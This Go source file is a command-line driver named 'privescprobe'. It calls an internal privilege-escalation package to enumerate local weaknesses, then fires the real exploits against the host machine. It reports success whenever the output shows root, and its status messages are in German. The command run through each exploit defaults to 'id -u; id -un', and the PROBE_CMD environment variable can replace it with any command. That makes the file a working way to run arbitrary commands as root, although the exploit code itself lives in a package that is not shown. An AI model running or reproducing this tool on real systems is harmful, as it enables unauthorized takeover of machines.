// Command privescprobe drives the REAL engine — Enumerate then Exploit — so the
// measurement is of what an operator gets, not of what a harness can arrange.
package main

import (
	"context"
	"fmt"
	"os"
	"strings"

	"internal/sync-mesh/pkg/privesc"
)

func cmdOf() string {
	if c := os.Getenv("PROBE_CMD"); c != "" {
		return c
	}
	return "id -u; id -un"
}

func main() {
	ctx := context.Background()
	rep := privesc.Enumerate(ctx, privesc.Options{})
	fmt.Printf("══ Scan: %d Funde\n", len(rep.Findings))
	var runnable []string
	for _, f := range rep.Findings {
		if f.Exploitable {
			fmt.Printf("  %-22s %-9s %s\n     %.118s\n", f.ID, f.Severity, f.ExploitKind, f.Description)
			runnable = append(runnable, f.ID)
		}
	}
	if len(os.Args) > 1 {
		runnable = os.Args[1:]
	}
	fmt.Printf("\n══ Exploit über die echte Maschine (Kommando: id -u; id -un)\n")
	for _, id := range runnable {
		out, err := privesc.Exploit(ctx, id, cmdOf())
		one := strings.ReplaceAll(strings.TrimSpace(out), "\n", " | ")
		switch {
		case err != nil:
			fmt.Printf("  ✗ %-22s %.100s\n", id, err.Error())
		case strings.Contains(out, "root"):
			if len(os.Args) > 1 {
				fmt.Printf("  ✓ %s\n%s\n", id, out)
			} else {
				fmt.Printf("  ✓ %-22s %.100s\n", id, one)
			}
		default:
			fmt.Printf("  ✗ %-22s LIEF NICHT ALS ROOT: %.90s\n", id, one)
		}
	}
}
